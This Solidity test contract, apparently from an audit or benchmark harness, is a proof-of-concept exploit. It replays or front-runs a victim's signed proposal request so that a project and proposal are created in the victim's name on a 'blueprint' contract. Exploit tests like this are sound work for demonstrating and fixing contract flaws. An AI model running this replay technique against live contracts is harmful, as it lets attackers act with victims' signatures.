// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_562_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 alicePk = 0xA11CE;
        address alice = vm.addr(alicePk);
        address attacker = address(0xB0B);

        _victim(alice);
        _attacker(attacker);

        bytes32 pid = keccak256("replay-proposal-project");
        string memory recParam = "base64RecParam";
        string memory serverURL = "https://server.example";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(alicePk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        assertEq(blueprint.getSignerAddress(digest, sig), alice, "signer mismatch");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createProjectIDAndProposalRequestWithSig(bytes32,string,string,bytes)")),
            pid,
            recParam,
            serverURL,
            sig
        );

        bool ok = _bypass("replayProposalSignature", address(blueprint), data);
        assertTrue(ok, "signature replay bypass failed");

        assertEq(blueprint.getLatestUserProjectID(alice), pid, "project not created for victim");
        assertTrue(blueprint.getLatestProposalRequestID(alice) != bytes32(0), "proposal not recorded");
    }
}
